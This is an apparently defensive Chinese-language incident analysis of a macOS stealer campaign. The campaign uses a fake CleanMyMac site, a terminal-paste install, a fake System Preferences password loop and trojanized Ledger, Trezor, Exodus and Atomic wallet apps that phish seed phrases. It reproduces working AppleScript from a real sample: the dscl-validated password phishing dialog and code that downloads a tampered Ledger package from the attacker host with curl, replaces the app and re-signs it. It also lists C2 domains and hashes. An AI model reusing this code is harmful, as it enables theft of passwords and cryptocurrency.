# [事件] macOS假CleanMyMac与钱包替换后弹出假Ledger Live三步恢复向导窃助记词

* **攻击类型**：ClickFix 终端命令诱导 + 假系统设置密码框窃取开机口令 + 桌面加密钱包 `app.asar` 替换后门（二阶段助记词向导/安全更新遮罩钓鱼） + 持久化远控
* **活跃时间与地区**：2026年3月披露（关联在野同族实样捕获于 2026年4月15日） · 面向全球 macOS 桌面与加密货币用户（内置独联体 CIS 地理围栏：检测到俄语键盘布局即上报 `cis_blocked` 并终止运行） · 影响 14 款 Chromium 浏览器 + Firefox/Safari、102 个浏览器钱包扩展及 23 款桌面钱包，并对其中 5 款 Electron 桌面钱包实施应用本体静默替换
* **涉事软件与样本**：伪装工具 `CleanMyMac`（仿冒站点 `cleanmymacos[.]org`，携带疑似付费投放渠道标识 `BUILD_NAME = PAds`）；恶意家族 **SHub Stealer**（与 MacSync Stealer / AmosStealer / Odyssey Stealer 同系 AppleScript 窃密家族）；被替换篡改的 5 款钱包客户端：**Exodus**、**Atomic Wallet**、**Ledger Wallet**、**Ledger Live**、**Trezor Suite**；持久化伪装谷歌更新器 `~/Library/LaunchAgents/com.google.keystone.agent.plist` 与 `~/Library/Application Support/Google/GoogleUpdate.app/Contents/MacOS/GoogleUpdate`；C2 基础设施 `res2erch-sl0ut[.]com`（`/debug/payload.applescript`、`/gate`）与 `wallets-gate[.]io/api/injection`；关联在野实样（家族 `AmosStealer-AppleScript` / 脚本自述 `MacSync Stealer 1.1.2_release`、`Build Tag: ytnew`，SHA-256 `6f33360d3a3dc60454a64d74e1ac586f6a184b3886df46471b10e520c5fe0644`，35,607 字节明文 `.vba`/AppleScript，C2 `https://nvoaagent[.]com/ledger/...` 与 `217.245.119.250`；本地样本总库路径 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AmosStealer-AppleScript_6f33360d3a3d_6f33360d3a3dc60454a64d74e1ac586f6a184b3886df46471b10e520c5fe0644.zip` 与 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AmosStealer-AppleScript_6f33360d3a3dc604.vba`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：仿冒 CleanMyMac 官网诱导用户主动在终端执行静默安装命令

* **行为序列与强迫交互**：
  1. 受害者通过搜索或疑似付费推广入口访问高仿 MacPaw CleanMyMac 的钓鱼站点 `cleanmymacos[.]org`。
  2. 网页不提供常规 `.dmg` 安装包下载链接，也不触发系统磁盘映像安全提示，而是伪装成“适合高级用户的静默安装选项（silent install）”，指示访客打开 macOS `Terminal` 粘贴一行命令并按回车执行，借用户主动执行绕过 Gatekeeper、公证（Notarization）与 XProtect 检测。
  3. 粘贴执行后，命令首先在终端打印一行看似来自官方的回显文本麻痹受害者，随后解码 Base64 隐藏链接，下载第一阶段 Loader 脚本并直接通过管道送入 `zsh` 运行。
* **真实诱骗原话 / 界面文案**：

> **【仿冒官网网页指引文案（Malwarebytes 披露）】**
> * `"Open Terminal and paste the following command"`（打开终端并粘贴以下命令）
>
> **【终端伪造回显文本】**
> * `"macOS-CleanMyMac-App: https://macpaw.com/cleanmymac/us/app"`

#### 阶段 2：地理围栏筛查与伪造 System Preferences 锁图标弹窗循环验密

* **行为序列与强迫交互**：
  1. 落地 Loader 首先检测 macOS 键盘设置中是否安装俄语键盘布局；若命中则向 C2 回传 `cis_blocked` 遥测并立即退出，否则收集外网 IP、主机名、macOS 版本、键盘区域及 32 位构建追踪哈希上传至 `res2erch-sl0ut[.]com`。
  2. 确认目标有效后，Loader 拉取并执行主载荷 `res2erch-sl0ut[.]com/debug/payload.applescript`，第一步即关闭当前 `Terminal` 窗口（关联实样 `6f33360d` 中为 `killall Terminal`）消除痕迹。
  3. 紧接着弹出高仿 macOS 原生系统提示框：标题为 `System Preferences`，搭配苹果系统自带挂锁图标，要求用户输入 macOS 登录开机密码（用于后续解锁钥匙串）。
  4. 恶意脚本调用原生命令 `dscl` 实时校验输入密码是否正确；若输错则记录错误口令并立即重弹（SHub 最多循环 10 次；关联实样 `6f33360d` 则直接剥离 Cancel 按钮，仅保留单一 `"Continue"` 按钮且配置 `giving up after 150` 超时在 `repeat` 死循环中持续重弹直至通过 `dscl . authonly` 验证）。
* **真实诱骗原话 / 界面文案**：

> **【假系统偏好设置密码弹窗原话（Malwarebytes 披露 SHub Stealer）】**
> * 窗口标题：`"System Preferences"`（系统偏好设置）
> * 弹窗提示：`"Required Application Helper. Please enter password for continue."`（需要应用程序辅助工具，请输入密码以继续。）
>
> **【关联同族在野实样伪系统密码框原话（SHA-256 `6f33360d` 源码直出）】**
> * 窗口标题：`"System Preferences"`
> * 弹窗提示：`"You should update the settings to launch the application."`（您需要更新设置以启动该应用程序。）
> * 操作按钮：仅单一 `"Continue"`（无取消按钮，150 秒超时后循环重弹）

#### 阶段 3：全盘搜刮凭据、替换 5 款桌面钱包 `app.asar` 并以假兼容报错退场

* **行为序列与强迫交互**：
  1. 拿到开机密码后，SHub 在 `/tmp/shub_<随机数>/` 下建立暂存目录，扫荡 14 款 Chromium 浏览器（Chrome、Brave、Edge、Opera、OperaGX、Vivaldi、Arc、Sidekick、Orion、Coccoc、Chrome Canary/Dev/Beta、Chromium）与 Firefox 的密码、Cookie、自动填充，扫描 102 个钱包扩展，抓取 Apple Keychain 数据库、iCloud 数据、Safari、Apple Notes、Telegram 会话以及 `.zsh_history`、`.bash_history`、`.gitconfig`（含开发者 API 密钥），打包 ZIP 上传至 `res2erch-sl0ut[.]com/gate` 后删除临时文件。
  2. 随后进入持久化阶段：在 `~/Library/LaunchAgents/com.google.keystone.agent.plist` 伪装 Google Keystone 更新服务，每 60 秒唤醒隐藏脚本采集 `IOPlatformUUID` 作为 Bot ID 向 C2 轮询接收并执行 Base64 远程指令。
  3. 同时针对本机已安装的 Electron 桌面加密钱包，SHub 强行结束钱包进程，从 C2 下载篡改后的核心逻辑包 `app.asar` 覆盖原应用包内文件，剥离原有数字签名并执行本地重签名（关联实样 `6f33360d` 中执行 `codesign -f -d -s -`），使 macOS 允许带毒钱包正常启动。
  4. 最后弹出一条伪造的系统兼容性报错框解释为何“CleanMyMac 未能打开”，误导受害者自行排查并不存在的兼容问题。
* **真实诱骗原话 / 界面文案**：

> **【窃密完成后伪造系统不兼容退场弹窗（Malwarebytes 披露）】**
> * `"Your Mac does not support this application. Try reinstalling or downloading the version for your system."`（您的 Mac 不支持此应用程序。请尝试重新安装或下载适用于您系统的版本。）

#### 阶段 4：受害者日常打开钱包触发假恢复向导或假安全更新交出助记词

* **行为序列与强迫交互**：
  1. 受害者此后启动已被替换 `app.asar` 的本地桌面钱包时，5 款钱包分别触发不同形态的二次诱骗收割：
     - **Ledger Wallet 与 Ledger Live**：启动后禁用 TLS 证书校验，5 秒后强行接管界面，弹出伪造的**三页恢复向导（fake three-page recovery wizard）**诱导受害者逐一输入助记词并回传 `wallets-gate[.]io/api/injection`；
     - **Trezor Suite**：加载完成后弹出高仿官方视觉风格的**全屏伪造关键安全更新遮罩（fake critical security update overlay）**要求输入助记词，并先调用钱包内置的 BIP39 库在本地校验词表合法性再回传 `wallets-gate[.]io/api/injection`，同时拦截 Redux store 禁用应用自身自动更新；
     - **Exodus 与 Atomic Wallet**：在每次用户解锁钱包时静默截获解锁密码与助记词（其中 Exodus 版本在网络过滤器中添加一行代码绕过其自带域名白名单，Atomic Wallet 因 CSP 允许任意 HTTPS 外联而直接发送），同样回传 `wallets-gate[.]io/api/injection` 并附带 `exodus` / `atomic` / `ledger` / `ledger_live` / `trezor_suite` 来源标识供后台路由分拣。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（篡改钱包二阶段 UI 诱导）】**
> * **Ledger Wallet / Ledger Live**：应用启动 5 秒后将界面替换为伪造的三页恢复向导，要求用户输入钱包恢复助记词（seed phrase）。
> * **Trezor Suite**：应用加载后展示匹配 Trezor Suite 界面风格的全屏伪造「关键安全更新」弹窗，要求用户输入助记词进行校验。

---

### 真实样本静态逆向与代码对抗特征

* **关联在野明文 AppleScript 实样逆向实证（SHA-256 `6f33360d3a3dc60454a64d74e1ac586f6a184b3886df46471b10e520c5fe0644`，35,607 字节）**：
  * **Terminal 消迹与系统口令闭环验证 (`getpwd` / `checkvalid`)**：脚本启动即执行 `killall Terminal`；随后弹出伪造 `System Preferences` 单按钮无取消弹窗（带系统挂锁图标 `/System/Library/CoreServices/CoreTypes.bundle/Contents/Resources/LockedIcon.icns` 与 150 秒超时自动重弹），经 `dscl . authonly` 验证开机密码真伪并落盘保存：
  ```applescript
  on checkvalid(username, password_entered)
          try
                  set result to do shell script "dscl . authonly " & quoted form of username & space & quoted form of password_entered
                  if result is not equal to "" then
                          return false
                  else
                          return true
                  end if
          on error
                  return false
          end try
  end checkvalid

  ...
  repeat
          set imagePath to "/System/Library/CoreServices/CoreTypes.bundle/Contents/Resources/LockedIcon.icns" as POSIX file
          set result to display dialog "You should update the settings to launch the application." default answer "" with icon imagePath buttons {"Continue"} default button "Continue" giving up after 150 with title "System Preferences" with hidden answer
          set password_entered to text returned of result
          if checkvalid(username, password_entered) then
              writeText(password_entered, writemind & "Password")
              return password_entered
          end if
  end repeat
  ```
  * **多目标浏览器、插件与 21 款桌面钱包扫荡**：内置 `Chromium`（13 款 Chromium 浏览器 + 40 余组插件 ID 列表）、`ChromiumWallets`（89 个加密货币扩展 ID 列表）、`Gecko`（Firefox / Zen / LibreWolf / Waterfox）、`DesktopWallets`（Exodus, Electrum, Atomic Wallet, Guarda, Coinomi, Sparrow, Wasabi, Bitcoin Core, Monero, Ledger Live, Ledger Wallet, Trezor Suite 等 21 个路径）、`Keychains`、`CloudKeys`（`~/.ssh`、`~/.aws`、`~/.kube`）、`Telegram`（`tdata`）及 `.zshrc`/`.zsh_history`/`.bash_history`/`.gitconfig`，随后打包为 `/tmp/osalogging.zip`（脚本信息头标注 `MacSync Stealer`、`Build Tag: ytnew`、`Version: 1.1.2_release (x64_86 & ARM)`、`IP: 217.245.119.250`）。
  * **Ledger Wallet / Ledger Live 本地替换与 Ad-Hoc 重签模块**：检测到 `/Applications/Ledger Wallet.app` 或 `/Applications/Ledger Live.app` 存在后，从 `https://nvoaagent[.]com/ledger/...` 或 `https://nvoaagent[.]com/ledger/live/...` 拉取带毒压缩包替换 `Contents/Resources/app.asar` 与 `Contents/Info.plist`，并立即调用 `codesign -f -d -s -` 完成本地临时重签以绕过应用完整性校验：
  ```applescript
  set LEDGERURL to "https://nvoaagent.com/ledger/live/93ea36a257de15f2fe3f9d5d32fb19ee6e040fa3cd57131dedc33c740d868a89"
  ...
  do shell script "curl -k --user-agent '...' -H 'api-key: 5190ef1733183a0dc63fb623357f56d6' -L " & quoted form of LEDGERURL & " -o " & quoted form of LEDGERDMGPATH
  do shell script "unzip -q -o " & quoted form of LEDGERDMGPATH & " -d " & quoted form of LEDGERMOUNT
  ...
  if app_exists then
          do shell script "cp -rf " & quoted form of LEDGERDEST & " " & quoted form of LEDGERTMPDEST
          do shell script "rm -rf " & quoted form of LEDGERDEST
          do shell script "mv " & quoted form of LEDGERTMPDEST & " " & quoted form of LEDGERDEST
          do shell script "mv " & quoted form of LEDGERPATH0 & " " & quoted form of LEDGERDESTFILE0
          do shell script "mv " & quoted form of LEDGERPATH1 & " " & quoted form of LEDGERDESTFILE1
          do shell script "codesign -f -d -s - " & quoted form of LEDGERDEST
  end if
  ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Malwarebytes: Fake CleanMyMac Backdoors Crypto Wallets on macOS](https://www.malwarebytes.com/blog/threat-intel/2026/03/fake-cleanmymac-site-installs-shub-stealer-and-backdoors-crypto-wallets)
* **真实下载样本**：
  * MalwareBazaar 归档：[6f33360d3a3dc60454a64d74e1ac586f6a184b3886df46471b10e520c5fe0644](https://bazaar.abuse.ch/sample/6f33360d3a3dc60454a64d74e1ac586f6a184b3886df46471b10e520c5fe0644/)
  * 完整 SHA-256：`6f33360d3a3dc60454a64d74e1ac586f6a184b3886df46471b10e520c5fe0644`
  * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AmosStealer-AppleScript_6f33360d3a3d_6f33360d3a3dc60454a64d74e1ac586f6a184b3886df46471b10e520c5fe0644.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AmosStealer-AppleScript_6f33360d3a3dc604.vba`
  * 本地语料解包路径：`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\6f33360d3a3dc604\6f33360d3a3dc60454a64d74e1ac586f6a184b3886df46471b10e520c5fe0644.vba`
